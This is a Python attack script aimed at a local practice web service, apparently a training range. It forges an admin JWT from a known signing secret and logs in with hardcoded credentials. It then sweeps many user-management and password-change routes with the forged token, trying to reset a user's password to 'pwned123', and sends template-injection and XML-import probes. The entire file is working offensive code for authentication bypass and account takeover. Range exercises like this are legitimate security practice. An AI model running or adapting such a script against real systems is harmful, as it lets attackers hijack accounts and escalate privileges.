import json, base64, hmac, hashlib, time, urllib.request, urllib.error

BASE = "http://127.0.0.1:8890"
SECRET = b"range-demo-secret-do-not-reuse"

def b64u(b): return base64.urlsafe_b64encode(b).decode().rstrip("=")

def make(payload, secret=SECRET):
    h = b64u(json.dumps({"alg":"HS256","typ":"JWT"},separators=(",",":")).encode())
    p = b64u(json.dumps(payload,separators=(",",":")).encode())
    s = b64u(hmac.new(secret, f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{s}"

def req(method, path, body=None, token=None, extra=None):
    headers = {}
    data = None
    if body is not None:
        data = json.dumps(body).encode(); headers["Content-Type"] = "application/json"
    if token: headers["Authorization"] = "Bearer " + token
    if extra: headers.update(extra)
    r = urllib.request.Request(BASE+path, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(r, timeout=10) as resp:
            return resp.status, resp.read().decode("utf-8","replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8","replace")
    except Exception as e:
        return None, str(e)

tok = make({"sub":"root","role":"admin","tenant":"t0","exp":int(time.time())+3600})
print("== forged L3 root token ==", tok[:40], "...")

print("\n== /health ==", req("GET","/health"))
print("\n== legit login matrix ==")
for u,p in [("alice","alice123"),("alice","WRONG"),("root","S3cr3t-R00t!2026"),("bob","bob123")]:
    st,b = req("POST","/api/login",{"username":u,"password":p})
    print(f"  login {u}/{p} -> {st} {b[:80]}")

print("\n== candidate password-write / user-mgmt routes (forged root/admin token) ==")
paths = ["/api/users","/api/users/1","/api/users/1/password","/api/admin/users",
 "/api/admin/user/1/password","/api/user/password","/api/account/password",
 "/api/change-password","/api/password","/api/password/reset","/api/user/reset",
 "/api/reset","/api/forgot","/api/password/change","/api/user","/api/users/password",
 "/api/account","/api/me/password","/api/profile/password","/api/admin/users/1/password"]
bodypw = {"password":"pwned123","new_password":"pwned123","user_id":1,
          "username":"alice","id":1,"sub":"alice"}
for pa in paths:
    res = []
    for m in ["POST","PUT","PATCH","DELETE"]:
        st,_ = req(m, pa, bodypw if m in ("POST","PUT","PATCH") else None, token=tok)
        res.append(f"{m}={st}")
    print(f"  {pa:32s} " + " ".join(res))

print("\n== actual existing write (POST) routes @L3, forged token ==")
for pa,bd in [("/api/render/run",{"filename":"logo.txt"}),
              ("/api/import",{"xml":"<x>1</x>"}),
              ("/api/render/template",{"template":"{{1+1}}"}),
              ("/api/coupon/redeem",{"code":"WELCOME50"}),
              ("/api/login",{"username":"alice","password":"alice123"})]:
    st,b = req("POST", pa, bd, token=tok)
    print(f"  POST {pa:26s} -> {st} {b[:90]}")

print("\n== non-POST/GET verbs on real routes (expect 501) ==")
for pa in ["/api/login","/api/orders/1","/api/user/profile","/admin","/api/fetch","/api/coupon/redeem"]:
    res=[]
    for m in ["PUT","PATCH","DELETE"]:
        st,_ = req(m, pa, {} if m!="DELETE" else None, token=tok)
        res.append(f"{m}={st}")
    print(f"  {pa:22s} " + " ".join(res))

print("\n== password unchanged check (after all write attempts) ==")
print("  alice/alice123   ->", req("POST","/api/login",{"username":"alice","password":"alice123"})[0])
print("  alice/pwned123   ->", req("POST","/api/login",{"username":"alice","password":"pwned123"})[0])
print("  root/S3cr3t-R00t!2026 ->", req("POST","/api/login",{"username":"root","password":"S3cr3t-R00t!2026"})[0])
